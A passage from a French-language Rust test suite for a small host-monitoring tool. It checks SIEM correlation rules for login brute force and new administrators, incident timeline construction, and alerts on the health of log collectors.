            entites.extend(c.analyser(&crate::tests_detection::evenement_siem("echec-session", &[("ip", ip), ("utilisateur", "essai")])).into_iter().map(|i| (i.regle, i.entite)));
        }
    }
    entites.extend(c.analyser(&crate::tests_detection::evenement_siem("ouverture-session", &[("ip", "192.0.2.10"), ("utilisateur", "essai")])).into_iter().map(|i| (i.regle, i.entite)));
    // R1 : la source des échecs ; R2 et R9 (adresse publique) : le compte qui a ouvert la session
    assert_eq!(entites, [("R1".to_string(), "source:192.0.2.10".to_string()), ("R1".into(), "source:192.0.2.11".into()), ("R2".into(), "compte:essai".into()),
                         ("R9".into(), "compte:essai".into())]);
    // L'alerte levée par l'incident porte son entité
    let mut c = Correlation::default();
    let i: Vec<_> = (0..5).flat_map(|_| c.analyser(&crate::tests_detection::evenement_siem("echec-session", &[("ip", "192.0.2.12"), ("utilisateur", "essai")]))).collect();
    let a = crate::siem::alerte_de_correlation(&i[0]);
    assert_eq!((a.regle.as_str(), a.entite.as_str()), ("COR-R1", "source:192.0.2.12"));
    // Dans le suivi : l'entité nommée par le producteur passe avant la destination ; R2 et R9 du même compte se rejoignent
    let mut a = alerte_incident("Alerte", "", "COR-R9", T0);
    a.destination = "incident : Session ouverte depuis Internet".into();
    a.entite = "compte:essai".into();
    let mut b = alerte_incident("Critique", "", "COR-R2", T0);
    b.destination = "incident : Session ouverte après une série d'échecs".into();
    b.entite = "compte:essai".into();
    let mut s = Vec::new();
    crate::incidents::appliquer(&mut s, &a, t0());
    crate::incidents::appliquer(&mut s, &b, t0() + 60);
    assert_eq!((s.len(), s[0].niveau.as_str(), s[0].regles.len()), (1, "Critique", 2));
    // Compte pour COR-R3
    let e = [crate::tests_detection::evenement_siem("compte-cree", &[("destination", r"POSTE\nouveau")]), crate::tests_detection::evenement_siem("ajout-administrateurs", &[("processus", r"POSTE\nouveau")])];
    let mut c = Correlation::default();
    let i: Vec<_> = e.iter().flat_map(|e| c.analyser(e)).collect();
    assert_eq!(i[0].entite, "compte:nouveau");
}

/// Une force brute répartie sur de nombreuses adresses n'ouvre pas un incident par adresse : au-delà de 10 entités
/// distinctes d'une règle en une heure, les suivantes sont regroupées
#[test]
fn chronologie_entites_regroupees_au_dela_du_seuil() {
    use crate::siem::{Correlation, MAX_ENTITES_PAR_REGLE};
    let mut c = Correlation::default();
    let mut entites = Vec::new();
    for k in 0..(MAX_ENTITES_PAR_REGLE + 3) {
        let ip = format!("10.0.0.{k}");
        for _ in 0..5 {
            entites.extend(c.analyser(&crate::tests_detection::evenement_siem("echec-session", &[("ip", ip.as_str()), ("utilisateur", "essai")])).into_iter().map(|i| i.entite));
        }
    }
    assert_eq!(entites.len(), MAX_ENTITES_PAR_REGLE + 3);
    assert_eq!(entites[MAX_ENTITES_PAR_REGLE - 1], format!("source:10.0.0.{}", MAX_ENTITES_PAR_REGLE - 1));
    assert!(entites[MAX_ENTITES_PAR_REGLE..].iter().all(|e| e == "COR-R1:regroupees"), "{entites:?}");
    let distinctes: std::collections::HashSet<_> = entites.iter().collect();
    assert_eq!(distinctes.len(), MAX_ENTITES_PAR_REGLE + 1);
}

#[test]
fn chronologie_concerne_selon_l_entite() {
    use crate::incidents::concerne;
    let prog = incident_chrono(r"programme:c:\outils\voleur.exe");
    assert!(concerne(&prog, &evenement_chrono("processus", T0, 1, &[("processus", "VOLEUR.exe")])));
    assert!(concerne(&prog, &evenement_chrono("reponse", T0, 1, &[("destination", r"c:\outils\voleur.exe")])), "action de réponse sur le programme");
    assert!(!concerne(&prog, &evenement_chrono("processus", T0, 1, &[("processus", "autre.exe")])));
    let dest = incident_chrono("destination:203.0.113.9");
    assert!(concerne(&dest, &evenement_chrono("reponse", T0, 1, &[("destination", "203.0.113.9")])));
    assert!(concerne(&dest, &evenement_chrono("connexion", T0, 1, &[("ip", "203.0.113.9")])));
    assert!(!concerne(&dest, &evenement_chrono("connexion", T0, 1, &[("ip", "203.0.113.90")])));
    let source = incident_chrono("source:192.0.2.10");
    assert!(concerne(&source, &evenement_chrono("securite", T0, 1, &[("ip", "192.0.2.10")])));
    assert!(!concerne(&source, &evenement_chrono("securite", T0, 1, &[("ip", "192.0.2.100")])), "adresse entière, pas un préfixe");
    let compte = incident_chrono("source:compte essai");
    assert!(concerne(&compte, &evenement_chrono("securite", T0, 1, &[("utilisateur", r"POSTE\essai")])));
    assert!(!concerne(&compte, &evenement_chrono("securite", T0, 1, &[("utilisateur", r"POSTE\essai2")])));
    let regle = incident_chrono("regle:DNS-001");
    assert!(concerne(&regle, &evenement_chrono("alerte", T0, 1, &[("regle", "DNS-001")])));
    assert!(!concerne(&regle, &evenement_chrono("alerte", T0, 1, &[("regle", "DNS-002")])));
    // Santé des collectes : concerne tous les incidents (trous de collecte)
    assert!(concerne(&regle, &evenement_chrono("sante", T0, 1, &[])));
}

#[test]
fn chronologie_ordre_fenetre_et_trous() {
    use crate::incidents::{construire, transition, EtatIncident};
    let mut i = incident_chrono(r"programme:c:\outils\a.exe");
    i.alertes.push(crate::incidents::ResumeAlerte { heure_utc: "2026-10-27T07:00:00Z".into(), regle: "PER-001".into(), niveau: "Alerte".into(),
                                                    processus: "a".into(), raisons: "nouveau démarrage".into(), ..Default::default() });
    transition(&mut i, EtatIncident::PrisEnCharge, "", "", "S-1-5-32-544", "h", "2026-10-27T07:45:00Z").unwrap();
    let evts = vec![
        evenement_chrono("processus", "2026-10-27T07:30:00Z", 9, &[("processus", "a.exe")]),
        evenement_chrono("processus", "2026-10-27T07:30:00Z", 4, &[("processus", "a.exe")]),
        evenement_chrono("processus", "2026-10-27T06:00:00Z", 1, &[("processus", "a.exe")]),
        evenement_chrono("processus", "2026-10-27T09:00:00Z", 2, &[("processus", "a.exe")]),
        evenement_chrono("sante", "2026-10-27T07:10:00Z", 3, &[("message", "journal Sécurité indisponible")]),
        evenement_chrono("processus", "", 0, &[("processus", "a.exe")]),
        evenement_chrono("alerte", "2026-10-27T07:00:00Z", 5, &[("processus", "a")]),
    ];
    let c = construire(&i, &evts, 3, "2026-10-27T10:00:00Z");
    let ordre: Vec<(String, u64)> = c.elements.iter().map(|e| (e.source.clone(), e.seq)).collect();
    // Alerte jointe (07:00), trou de collecte (07:10), deux événements de 07:30 ordonnés par Seq, transition (07:45) ;
    // 06:00 hors fenêtre (avant 06:30), 09:00 dans la fenêtre (jusqu'à 08:30) : non ; alerte du SIEM écartée
    assert_eq!(ordre, [("alerte".to_string(), 0), ("sante".into(), 3), ("processus".into(), 4), ("processus".into(), 9), ("transition".into(), 0)]);
    assert_eq!((c.sans_heure_utc, c.pertes_siem, c.tronquee), (1, 3, false));
    assert_eq!((c.depuis_utc.as_str(), c.jusqua_utc.as_str()), ("2026-10-27T06:30:00Z", "2026-10-27T08:30:00Z"));
}

#[test]
fn chronologie_bornee_tronquee() {
    use crate::incidents::{construire, MAX_ELEMENTS};
    let i = incident_chrono("regle:DNS-001");
    let evts: Vec<_> = (0..5000u64).map(|k| evenement_chrono("securite", "2026-10-27T07:30:00Z", k + 1, &[("regle", "DNS-001")])).collect();
    let c = construire(&i, &evts, 0, "x");
    assert!(c.tronquee);
    assert_eq!(c.elements.len(), MAX_ELEMENTS);
    assert_eq!((c.elements[0].seq, c.elements[MAX_ELEMENTS - 1].seq), (1, 5000), "premiers et derniers gardés");
    let long = evenement_chrono("securite", "2026-10-27T07:30:00Z", 1, &[("regle", "DNS-001"), ("message", &"m".repeat(5000))]);
    assert!(construire(&i, &[long], 0, "x").elements[0].texte.chars().count() <= 400, "texte borné");
}

/// S96-02 : un identifiant relu qui sortirait du dossier des chronologies écarte l'incident. Lecture du SIEM par entité :
/// le texte cherché est ce que `concerne` compare, sous sa forme JSON
#[test]
fn chronologie_identifiant_et_cle_de_recherche() {
    use crate::incidents::{cle_recherche, lire_suivi_texte};
    let (s, ecartes) = lire_suivi_texte(r#"[{"Id":"a1-b2"},{"Id":"..\\..\\x"},{"Id":"a/b"},{"Id":""}]"#).unwrap();
    assert_eq!((s.len(), s[0].id.as_str(), ecartes), (1, "a1-b2", 3));
    assert_eq!(cle_recherche(r"programme:c:\outils\Voleur.exe"), "voleur");
    assert_eq!(cle_recherche("source:192.0.2.10"), "192.0.2.10");
    assert_eq!(cle_recherche("source:compte Essai"), "essai");
    assert_eq!(cle_recherche("compte:essai"), "essai");
    assert_eq!(cle_recherche(r"destination:c:\données\a"), r"c:\\données\\a", "forme JSON");
    assert_eq!(cle_recherche("regle:DNS-001"), "dns-001");
    assert_eq!(cle_recherche("COR-R1:regroupees"), "");
    // Le texte cherché se trouve bien dans la ligne écrite par le SIEM
    let e = evenement_chrono("securite", T0, 1, &[("destination", r"C:\Données\a")]);
    assert!(serde_json::to_string(&e).unwrap().to_lowercase().contains(&cle_recherche(r"destination:c:\données\a")));
}

/// D3 : un événement qui porte un chemin complet n'est rattaché que par ce chemin ; par le nom seul, il est signalé
#[test]
fn chronologie_lien_par_le_nom_signale() {
    use crate::incidents::{construire, lien, Lien};
    let i = incident_chrono(r"programme:c:\outils\svchost.exe");
    assert_eq!(lien(&i, &evenement_chrono("processus", T0, 1, &[("processus", r"C:\Windows\System32\svchost.exe")])), None, "autre chemin");
    assert_eq!(lien(&i, &evenement_chrono("processus", T0, 1, &[("processus", r"C:\Outils\svchost.exe")])), Some(Lien::Exact));
    assert_eq!(lien(&i, &evenement_chrono("processus", T0, 1, &[("processus", "svchost.exe")])), Some(Lien::ParNom));
    let c = construire(&i, &[evenement_chrono("processus", "2026-10-27T07:30:00Z", 1, &[("processus", "svchost.exe")])], 0, "x");
    assert!(c.elements[0].par_nom);
    assert!(serde_json::to_string(&c).unwrap().contains("\"ParNom\":true"));
}

/// R3-D1 : une chronologie n'est commencée qu'avec ses 5 s pleines dans le tour
#[test]
fn chronologie_commencee_avec_son_budget_plein() {
    use crate::incidents::peut_commencer;
    use std::time::Duration;
    assert!(peut_commencer(Duration::from_secs(10)));
    assert!(peut_commencer(Duration::from_secs(5)));
    assert!(!peut_commencer(Duration::from_millis(4999)));
    assert!(!peut_commencer(Duration::ZERO));
}

#[test]
fn chronologie_a_recalculer_au_changement() {
    use crate::incidents::{a_recalculer, repere};
    let mut i = incident_chrono("regle:DNS-001");
    let mut calcules = std::collections::HashMap::new();
    assert_eq!(a_recalculer(std::slice::from_ref(&i), &calcules, 50).len(), 1, "jamais calculée");
    calcules.insert(i.id.clone(), repere(&i));
    assert!(a_recalculer(std::slice::from_ref(&i), &calcules, 50).is_empty(), "inchangée");
    i.nombre_alertes += 1;
    assert_eq!(a_recalculer(std::slice::from_ref(&i), &calcules, 50).len(), 1, "nouvelle alerte");
    let many: Vec<_> = (0..80).map(|k| crate::incidents::IncidentSuivi { id: format!("i{k}"), ..Default::default() }).collect();
    let pris = a_recalculer(&many, &std::collections::HashMap::new(), 50);
    assert_eq!((pris.len(), pris[0].id.as_str()), (50, "i79"), "50 au plus, les plus récents d'abord");
}

/// Second audit, B-5-01 : au-delà de 20 transitions (plafond de l'historique gardé), le repère changeait plus et la
/// chronologie n'était plus recalculée. Le repère suit le nombre total de transitions ; la liste gardée reste bornée
#[test]
fn chronologie_recalculee_au_dela_de_20_transitions() {
    use crate::incidents::{a_recalculer, borner_incident, repere, transition, EtatIncident};
    let mut i = incident_chrono("regle:DNS-001");
    let mut calcules = std::collections::HashMap::new();
    for k in 1..=25u32 {
        calcules.insert(i.id.clone(), repere(&i));
        let (vers, motif) = if i.etat == EtatIncident::Clos { (EtatIncident::Ouvert, "") } else { (EtatIncident::Clos, "Resolu") };
        transition(&mut i, vers, motif, &format!("t{k}"), "S-1-5-32-544", "h", "2026-10-27T07:45:00Z").unwrap();
        assert_eq!(a_recalculer(std::slice::from_ref(&i), &calcules, 50).len(), 1, "transition {k} : chronologie à recalculer");
        assert!(i.transitions.len() <= 20, "historique gardé borné");
    }
    assert_eq!((i.transitions.len(), i.nombre_transitions), (20, 25));
    assert_eq!(i.transitions[19].note, "t25", "les dernières gardées");
    // Relu (fichier) : le compteur est gardé, le repère est le même
    let mut relu = i.clone();
    borner_incident(&mut relu);
    assert_eq!(repere(&relu), repere(&i));
    // Suivi écrit avant la correction (compteur absent, 20 transitions gardées) : même repère qu'avant, pas de
    // recalcul inutile au démarrage ; la transition suivante le change
    let mut ancien = i.clone();
    ancien.nombre_transitions = 0;
    assert_eq!(repere(&ancien), format!("{}|20|{}", ancien.derniere_activite_utc, ancien.nombre_alertes));
    let avant = repere(&ancien);
    let vers = if ancien.etat == EtatIncident::Clos { EtatIncident::Ouvert } else { EtatIncident::PrisEnCharge };
    transition(&mut ancien, vers, "", "", "S-1-5-32-544", "h", "2026-10-27T07:46:00Z").unwrap();
    assert_ne!(repere(&ancien), avant);
    assert_eq!(ancien.nombre_transitions, 21);
}

// ------------------------------------------------------------ phase 4, PR 4.4a : santé des collectes

fn sante_etats(indispo: &[crate::collectes::Collecte], desactivees: &[crate::collectes::Collecte]) -> Vec<(crate::collectes::Collecte, crate::collectes::EtatPublie, bool)> {
    use crate::collectes::{EtatPublie, TOUTES};
    TOUTES.iter().map(|c| (*c, if indispo.contains(c) { EtatPublie::Indisponible("lecture impossible".into()) }
        else if desactivees.contains(c) { EtatPublie::Desactivee("par choix".into()) } else { EtatPublie::Active }, false)).collect()
}

/// Comme `sante_etats`, ces collectes muettes seulement (notées actives, sans lecture depuis plus de trois périodes)
fn sante_muettes(muettes: &[crate::collectes::Collecte]) -> Vec<(crate::collectes::Collecte, crate::collectes::EtatPublie, bool)> {
    sante_etats(muettes, &[]).into_iter().map(|(c, e, _)| (c, e, muettes.contains(&c))).collect()
}

/// Relecture de #98, D1 : après une veille, les listes de menaces (relues toutes les heures) restent muettes jusqu'à
/// leur prochain tour ; ce silence seul ne lève pas SAN-001. Notées indisponibles par leur source : SAN-001. Une
/// collecte relue souvent (journal Sécurité) compte son silence
#[test]
fn sante_veille_silence_des_listes_sans_constat() {
    use crate::collectes::Collecte::{JournalSecurite, ListesMenaces};
    let mut s = crate::sante::Sante::default();
    s.observer(&sante_muettes(&[ListesMenaces]), 0, 0);
    assert!(s.observer(&sante_muettes(&[ListesMenaces]), 0, 3 * 3600).1.is_empty(), "silence seul après une veille");
    let (c, _) = s.observer(&sante_muettes(&[ListesMenaces]), 0, 3 * 3600 + 30);
    assert!(c.is_empty(), "historique : rien de nouveau");
    let mut s = crate::sante::Sante::default();
    s.observer(&sante_etats(&[ListesMenaces], &[]), 0, 0);
    assert_eq!(s.observer(&sante_etats(&[ListesMenaces], &[]), 0, 1800).1.len(), 1, "notée indisponible par la source");
    let mut s = crate::sante::Sante::default();
    s.observer(&sante_muettes(&[JournalSecurite]), 0, 0);
    assert_eq!(s.observer(&sante_muettes(&[JournalSecurite]), 0, 1800).1.len(), 1, "journal muet 30 min");
    assert!(crate::sante::silence_compte(crate::collectes::Collecte::EtatDefender));
    assert!(!crate::sante::silence_compte(ListesMenaces));
}

/// Audit de #98, S98-01 : rétablie, une collecte peut de nouveau être signalée sans attendre 24 h ; de même pour
/// Defender aveugle
#[test]
fn sante_rappel_remis_a_zero_au_retablissement() {
    use crate::collectes::Collecte::{Connexions, EtatDefender, JournalDefender};
    let mut s = crate::sante::Sante::default();
    s.observer(&sante_etats(&[Connexions], &[]), 0, 0);
    assert_eq!(s.observer(&sante_etats(&[Connexions], &[]), 0, 1800).1.len(), 1, "panne d'essai");
    assert_eq!(s.observer(&sante_etats(&[], &[]), 0, 2000).1.len(), 1, "SAN-002");
    s.observer(&sante_etats(&[Connexions], &[]), 0, 3000);
    let (_, a) = s.observer(&sante_etats(&[Connexions], &[]), 0, 4800);
    assert_eq!(sante_regles(&a), [("SAN-001".to_string(), "Alerte".to_string(), "Connexions".to_string())], "vraie panne signalée");
    let mut s = crate::sante::Sante::default();
    s.observer(&sante_etats(&[JournalDefender, EtatDefender], &[]), 0, 0);
    assert_eq!(s.observer(&sante_etats(&[JournalDefender, EtatDefender], &[]), 0, 1800).1.len(), 1);
    s.observer(&sante_etats(&[], &[]), 0, 2000);
    s.observer(&sante_etats(&[JournalDefender, EtatDefender], &[]), 0, 3000);
    let (_, a) = s.observer(&sante_etats(&[JournalDefender, EtatDefender], &[]), 0, 4800);
    assert_eq!(sante_regles(&a).into_iter().map(|x| x.0).collect::<Vec<_>>(), ["SAN-003"], "Defender de nouveau aveugle");
}

fn sante_regles(a: &[crate::commun::Alerte]) -> Vec<(String, String, String)> {
    a.iter().map(|x| (x.regle.clone(), x.niveau.clone(), x.destination.clone())).collect()
}

/// Audit du 2026-11-23, A-6-3 : SAN-013 à la première perte d'événements du SIEM, au premier plafond du jour atteint et à
/// la première purge par la taille ; une hausse d'un compteur déjà signalé : une fois par 24 h au plus
#[test]
fn sante_san013_historique_incomplet() {
    use crate::siem::CompteursSiem;
    let mut s = crate::sante::Sante::default();
    let t0 = 1_000_000;
    assert!(s.observer_siem(CompteursSiem::default(), t0).is_none(), "rien de perdu : rien");
    let a = s.observer_siem(CompteursSiem { pertes: 1, ..Default::default() }, t0).expect("première perte");
    assert_eq!(sante_regles(&[a.clone()]), [("SAN-013".to_string(), "Alerte".to_string(), "mini-SIEM".to_string())]);
    assert!(a.raisons.contains("1 événement(s) perdu(s)"), "{}", a.raisons);
    assert!(s.observer_siem(CompteursSiem { pertes: 50, ..Default::default() }, t0 + 60).is_none(), "hausse : pas avant 24 h");
    let b = s.observer_siem(CompteursSiem { pertes: 50, plafonnes: 3, ..Default::default() }, t0 + 120).expect("premier plafond, même dans les 24 h");
    assert!(b.raisons.contains("plafond du jour") && b.raisons.contains("3 événement(s)"), "{}", b.raisons);
    let c = s.observer_siem(CompteursSiem { pertes: 50, plafonnes: 3, purges_taille: 1, ..Default::default() }, t0 + 180).expect("première purge par la taille");
    assert!(c.raisons.contains("supprimé(s) pour la taille"), "{}", c.raisons);
    assert!(s.observer_siem(CompteursSiem { pertes: 50, plafonnes: 3, purges_taille: 1, ..Default::default() }, t0 + 200_000).is_none(), "rien de nouveau");
    assert!(s.observer_siem(CompteursSiem { pertes: 51, plafonnes: 3, purges_taille: 1, ..Default::default() }, t0 + 200_000).is_some(), "hausse après 24 h");
}

/// Écrivain d'essai du SIEM : garde ce qu'il reçoit ; en panne, il écrit trois octets puis refuse (disque plein)
#[derive(Clone, Default)]
struct EcrivainEssai {
    recu: std::rc::Rc<std::cell::RefCell<Vec<u8>>>,
    /// 0 : écrit ; 1 : trois octets puis refus ; 2 : refus
    panne: std::rc::Rc<std::cell::Cell<u8>>,
}

impl std::io::Write for EcrivainEssai {
    fn write(&mut self, b: &[u8]) -> std::io::Result<usize> {
        match self.panne.get() {
            0 => {
                self.recu.borrow_mut().extend_from_slice(b);
                Ok(b.len())
            }
            1 => {
                self.panne.set(2);
                let n = b.len().min(3);
                self.recu.borrow_mut().extend_from_slice(&b[..n]);
                Ok(n)
            }
            _ => Err(std::io::Error::other("disque plein (essai)")),
        }
    }
    fn flush(&mut self) -> std::io::Result<()> {
        Ok(())
    }
}

/// Audit du 2026-11-29, D-21 : ouverture ou écriture du fichier du jour en échec, l'événement n'est jamais tenu pour écrit ;
/// après une écriture coupée, l'événement suivant reste lisible
#[test]
fn siem_echec_d_ecriture_rendu() {
    use crate::siem::{ecrire_evenement, Ecriture, Evenement, FichierJour, PLAFOND_JOUR};
    let ev = |heure: &str, message: &str| Evenement { heure: heure.into(), message: message.into(), ..Default::default() };
    let w = EcrivainEssai::default();
    let ouvrir = |taille: u64| { let w = w.clone(); move |jour: &str| { assert_eq!(jour.len(), 8); Ok((w, taille)) } };
    let refus = |_: &str| Err(std::io::Error::other("violation de partage (essai)"));
    let lisibles = || String::from_utf8_lossy(&w.recu.borrow()).lines().filter_map(|l| serde_json::from_str::<Evenement>(l).ok()).map(|e| e.message).collect::<Vec<_>>();
    let mut f: Option<FichierJour<EcrivainEssai>> = None;
    // Ouverture refusée (fichier tenu) : échec, avec sa raison ; essayée de nouveau à l'événement suivant
    let r = ecrire_evenement(&mut f, &ev("2026-11-30 10:00:00", "a"), refus);
    assert!(matches!(&r, Ecriture::Echec(x) if x.contains("violation de partage")), "{r:?}");
    assert!(f.is_none() && lisibles().is_empty());
    // Témoin : ouverture et écriture réussies
    assert_eq!(ecrire_evenement(&mut f, &ev("2026-11-30 10:00:01", "b"), ouvrir(0)), Ecriture::Ecrit);
    assert_eq!(lisibles(), ["b"]);
    // Écriture coupée, puis refusée : deux échecs ; l'événement d'après est écrit sur sa propre ligne
    w.panne.set(1);
    for _ in 0..2 {
        let r = ecrire_evenement(&mut f, &ev("2026-11-30 10:00:02", "c"), ouvrir(0));
        assert!(matches!(&r, Ecriture::Echec(x) if x.contains("disque plein")), "{r:?}");
    }
    w.panne.set(0);
    assert_eq!(ecrire_evenement(&mut f, &ev("2026-11-30 10:00:03", "d"), ouvrir(0)), Ecriture::Ecrit);
    assert_eq!(ecrire_evenement(&mut f, &ev("2026-11-30 10:00:04", "e"), ouvrir(0)), Ecriture::Ecrit);
    assert_eq!(lisibles(), ["b", "d", "e"]);
    // Changement de jour refusé : jamais écrit dans le fichier de la veille
    assert!(matches!(ecrire_evenement(&mut f, &ev("2026-12-01 00:00:00", "g"), refus), Ecriture::Echec(_)));
    assert_eq!(lisibles(), ["b", "d", "e"]);
    // Heure illisible : pas de fichier du jour, échec ; plafond du jour : sa propre issue
    assert!(matches!(ecrire_evenement(&mut f, &ev("", "h"), ouvrir(0)), Ecriture::Echec(_)));
    f = None;
    assert_eq!(ecrire_evenement(&mut f, &ev("2026-11-30 10:00:05", "i"), ouvrir(PLAFOND_JOUR)), Ecriture::Plafonne);
    assert_eq!(lisibles(), ["b", "d", "e"]);
}

/// D-21 : un événement non écrit est compté, et SAN-013 se lève à la première perte ; la boucle compte l'échec, et ne dit
/// « enregistré » que ce qui a été écrit
#[test]
fn siem_non_ecrit_compte_et_san013() {
    use crate::siem::{compter_non_ecrit, CompteursSiem};
    // Compteur et journal de l'essai : rien n'est écrit dans le vrai dossier de données
    let compteur = std::sync::atomic::AtomicU64::new(0);
    let mut dites = Vec::new();
    for _ in 0..11 {
        compter_non_ecrit("essai", &compteur, |l| dites.push(l.to_string()));
    }
    assert_eq!(compteur.load(std::sync::atomic::Ordering::Relaxed), 11);
    assert_eq!(dites.len(), 2, "1re et 10e : {dites:?}");
    assert!(dites[0].contains(": 1 événement(s) non écrit(s)") && dites[1].contains(": 10 événement(s)") && dites[1].ends_with("essai"), "{dites:?}");
    let mut s = crate::sante::Sante::default();
    let t0 = 1_000_000;
    assert!(s.observer_siem(CompteursSiem::default(), t0).is_none(), "témoin : rien de perdu, rien");
    assert!(s.observer_siem(CompteursSiem { pertes: 1, ..Default::default() }, t0).is_some());
    let a = s.observer_siem(CompteursSiem { pertes: 1, non_ecrits: 1, ..Default::default() }, t0 + 60).expect("première perte à l'écriture, même dans les 24 h");
    assert_eq!(sante_regles(&[a.clone()]), [("SAN-013".to_string(), "Alerte".to_string(), "mini-SIEM".to_string())]);
    assert!(a.raisons.contains("1 événement(s) non écrit(s), fichier du jour"), "{}", a.raisons);
    assert!(s.observer_siem(CompteursSiem { pertes: 1, non_ecrits: 9, ..Default::default() }, t0 + 120).is_none(), "hausse : pas avant 24 h");
    assert!(s.observer_siem(CompteursSiem { pertes: 1, non_ecrits: 9, ..Default::default() }, t0 + 200_000).is_some(), "hausse après 24 h");
    let siem = include_str!("siem.rs").replace("\r\n", "\n");
    let i = siem.find("\nfn boucle(").unwrap();
    let corps = &siem[i..i + siem[i..].find("\n}\n").unwrap()];
    assert!(corps.contains("Ecriture::Echec(raison) => compter_non_ecrit(&raison, &NON_ECRITS, commun::journal),"));
    assert!(siem.contains("non_ecrits: NON_ECRITS.load(Relaxed)"), "compteur lu par le fil « sante »");
    let bras = corps.find("Ecriture::Ecrit => {").expect("bras de l'événement écrit");
    assert!(corps[bras..].find("ecrits += 1;").is_some() && corps.matches("ecrits += 1;").count() == 1, "compté seulement une fois écrit");
}

#[test]
fn sante_collecte_muette_30_min() {
    use crate::collectes::Collecte::JournalSecurite;
    let mut s = crate::sante::Sante::default();
    let t0 = 1_000_000;
    assert!(s.observer(&sante_etats(&[], &[]), 0, t0).1.is_empty());
    assert!(s.observer(&sante_etats(&[JournalSecurite], &[]), 0, t0 + 60).1.is_empty());
    assert!(s.observer(&sante_etats(&[JournalSecurite], &[]), 0, t0 + 60 + 1799).1.is_empty(), "pas avant 30 min");
    let (_, a) = s.observer(&sante_etats(&[JournalSecurite], &[]), 0, t0 + 60 + 1800);
    assert_eq!(sante_regles(&a), [("SAN-001".to_string(), "Alerte".to_string(), "JournalSecurite".to_string())]);
    assert!(a[0].raisons.contains("depuis 30 min") && a[0].raisons.contains("lecture impossible"), "{}", a[0].raisons);
    assert!(s.observer(&sante_etats(&[JournalSecurite], &[]), 0, t0 + 7200).1.is_empty(), "une fois par 24 h");
}

#[test]
fn sante_collecte_revenue_avant_30_min() {
    use crate::collectes::Collecte::Connexions;
    let mut s = crate::sante::Sante::default();
    s.observer(&sante_etats(&[], &[]), 0, 0);
    s.observer(&sante_etats(&[Connexions], &[]), 0, 10);
    s.observer(&sante_etats(&[], &[]), 0, 1000);
    let (_, a) = s.observer(&sante_etats(&[Connexions], &[]), 0, 1100);
    assert!(a.is_empty());
    assert!(s.observer(&sante_etats(&[Connexions], &[]), 0, 1100 + 1799).1.is_empty(), "la panne recommence à zéro");
    // Une collecte non critique ne lève jamais SAN-001
    let mut s = crate::sante::Sante::default();
    s.observer(&sante_etats(&[crate::collectes::Collecte::Extensions], &[]), 0, 0);
    assert!(s.observer(&sante_etats(&[crate::collectes::Collecte::Extensions], &[]), 0, 99_999).1.is_empty());
}

#[test]
fn sante_collecte_retablie() {
    use crate::collectes::Collecte::Processus;
    let mut s = crate::sante::Sante::default();
    s.observer(&sante_etats(&[Processus], &[]), 0, 0);
    assert_eq!(s.observer(&sante_etats(&[Processus], &[]), 0, 1800).1.len(), 1);
    let (_, a) = s.observer(&sante_etats(&[], &[]), 0, 2400);
    assert_eq!(sante_regles(&a), [("SAN-002".to_string(), "Info".to_string(), "Processus".to_string())]);
    assert!(a[0].raisons.contains("après 40 min"), "{}", a[0].raisons);
    assert!(s.observer(&sante_etats(&[], &[]), 0, 2500).1.is_empty(), "une seule fois");
}

#[test]
fn sante_desactivee_sans_alerte() {
    use crate::collectes::Collecte::{JournalSecurite, ListesMenaces};
    let mut s = crate::sante::Sante::default();
    for t in [0, 1800, 90_000] {
        assert!(s.observer(&sante_etats(&[], &[JournalSecurite, ListesMenaces]), 0, t).1.is_empty());
    }
}

#[test]
fn sante_inconnue_compte_indisponible() {
    use crate::collectes::{Collecte::ListesMenaces, EtatPublie};
    let mut s = crate::sante::Sante::default();
    let mut e = sante_etats(&[], &[]);
    e.iter_mut().find(|(c, _, _)| *c == ListesMenaces).unwrap().1 = EtatPublie::Inconnue;
    s.observer(&e, 0, 0);
    let (_, a) = s.observer(&e, 0, 1800);
    assert_eq!(a.len(), 1);
    assert!(a[0].raisons.contains("jamais lue"), "{}", a[0].raisons);
}

#[test]
fn sante_defender_aveugle_critique() {
    use crate::collectes::Collecte::{EtatDefender, JournalDefender};
    let mut s = crate::sante::Sante::default();
    s.observer(&sante_etats(&[JournalDefender], &[]), 0, 0);
    s.observer(&sante_etats(&[JournalDefender, EtatDefender], &[]), 0, 600);
    // Journal muet depuis 0, état depuis 600 : SAN-001 du journal à 1800, puis SAN-003 à 2400 (les deux depuis 30 min)
    assert_eq!(sante_regles(&s.observer(&sante_etats(&[JournalDefender, EtatDefender], &[]), 0, 1800).1),
               [("SAN-001".to_string(), "Alerte".to_string(), "JournalDefender".to_string())]);
    let (_, a) = s.observer(&sante_etats(&[JournalDefender, EtatDefender], &[]), 0, 2400);
    assert_eq!(sante_regles(&a), [("SAN-003".to_string(), "Critique".to_string(), "Microsoft Defender".to_string())], "SAN-003 seul, sans SAN-001 de l'état");
    assert!(s.observer(&sante_etats(&[JournalDefender, EtatDefender], &[]), 0, 5000).1.is_empty());
    // Retour : SAN-002 pour les deux
    let (_, a) = s.observer(&sante_etats(&[], &[]), 0, 6000);
    let r: Vec<_> = sante_regles(&a).into_iter().map(|x| (x.0, x.2)).collect();
    assert_eq!(r, [("SAN-002".to_string(), "JournalDefender".to_string()), ("SAN-002".into(), "EtatDefender".into())]);
}

#[test]
fn sante_defender_un_seul_collecteur() {
    use crate::collectes::Collecte::EtatDefender;
    let mut s = crate::sante::Sante::default();
    s.observer(&sante_etats(&[EtatDefender], &[]), 0, 0);
    let (_, a) = s.observer(&sante_etats(&[EtatDefender], &[]), 0, 1800);
    assert_eq!(sante_regles(&a), [("SAN-001".to_string(), "Alerte".to_string(), "EtatDefender".to_string())], "pas de SAN-003");
}

#[test]
fn sante_rappel_apres_24_h() {
    use crate::collectes::Collecte::Connexions;
    let mut s = crate::sante::Sante::default();
    s.observer(&sante_etats(&[Connexions], &[]), 0, 0);
    assert_eq!(s.observer(&sante_etats(&[Connexions], &[]), 0, 1800).1.len(), 1);
    assert!(s.observer(&sante_etats(&[Connexions], &[]), 0, 1800 + 86_399).1.is_empty());
    assert_eq!(s.observer(&sante_etats(&[Connexions], &[]), 0, 1800 + 86_400).1.len(), 1, "rappel après 24 h");
}

#[test]
fn sante_historique_au_changement_et_instable() {
    use crate::collectes::{Collecte::{Extensions, JournalDns}, EtatPublie, TOUTES};
    let mut s = crate::sante::Sante::default();
    // Démarrage : Inconnue puis Active, tu
    let inconnues: Vec<_> = TOUTES.iter().map(|c| (*c, EtatPublie::Inconnue, false)).collect();
    assert!(s.observer(&inconnues, 0, 0).0.is_empty());
    assert!(s.observer(&sante_etats(&[], &[]), 0, 30).0.is_empty(), "Inconnue → Active tu");
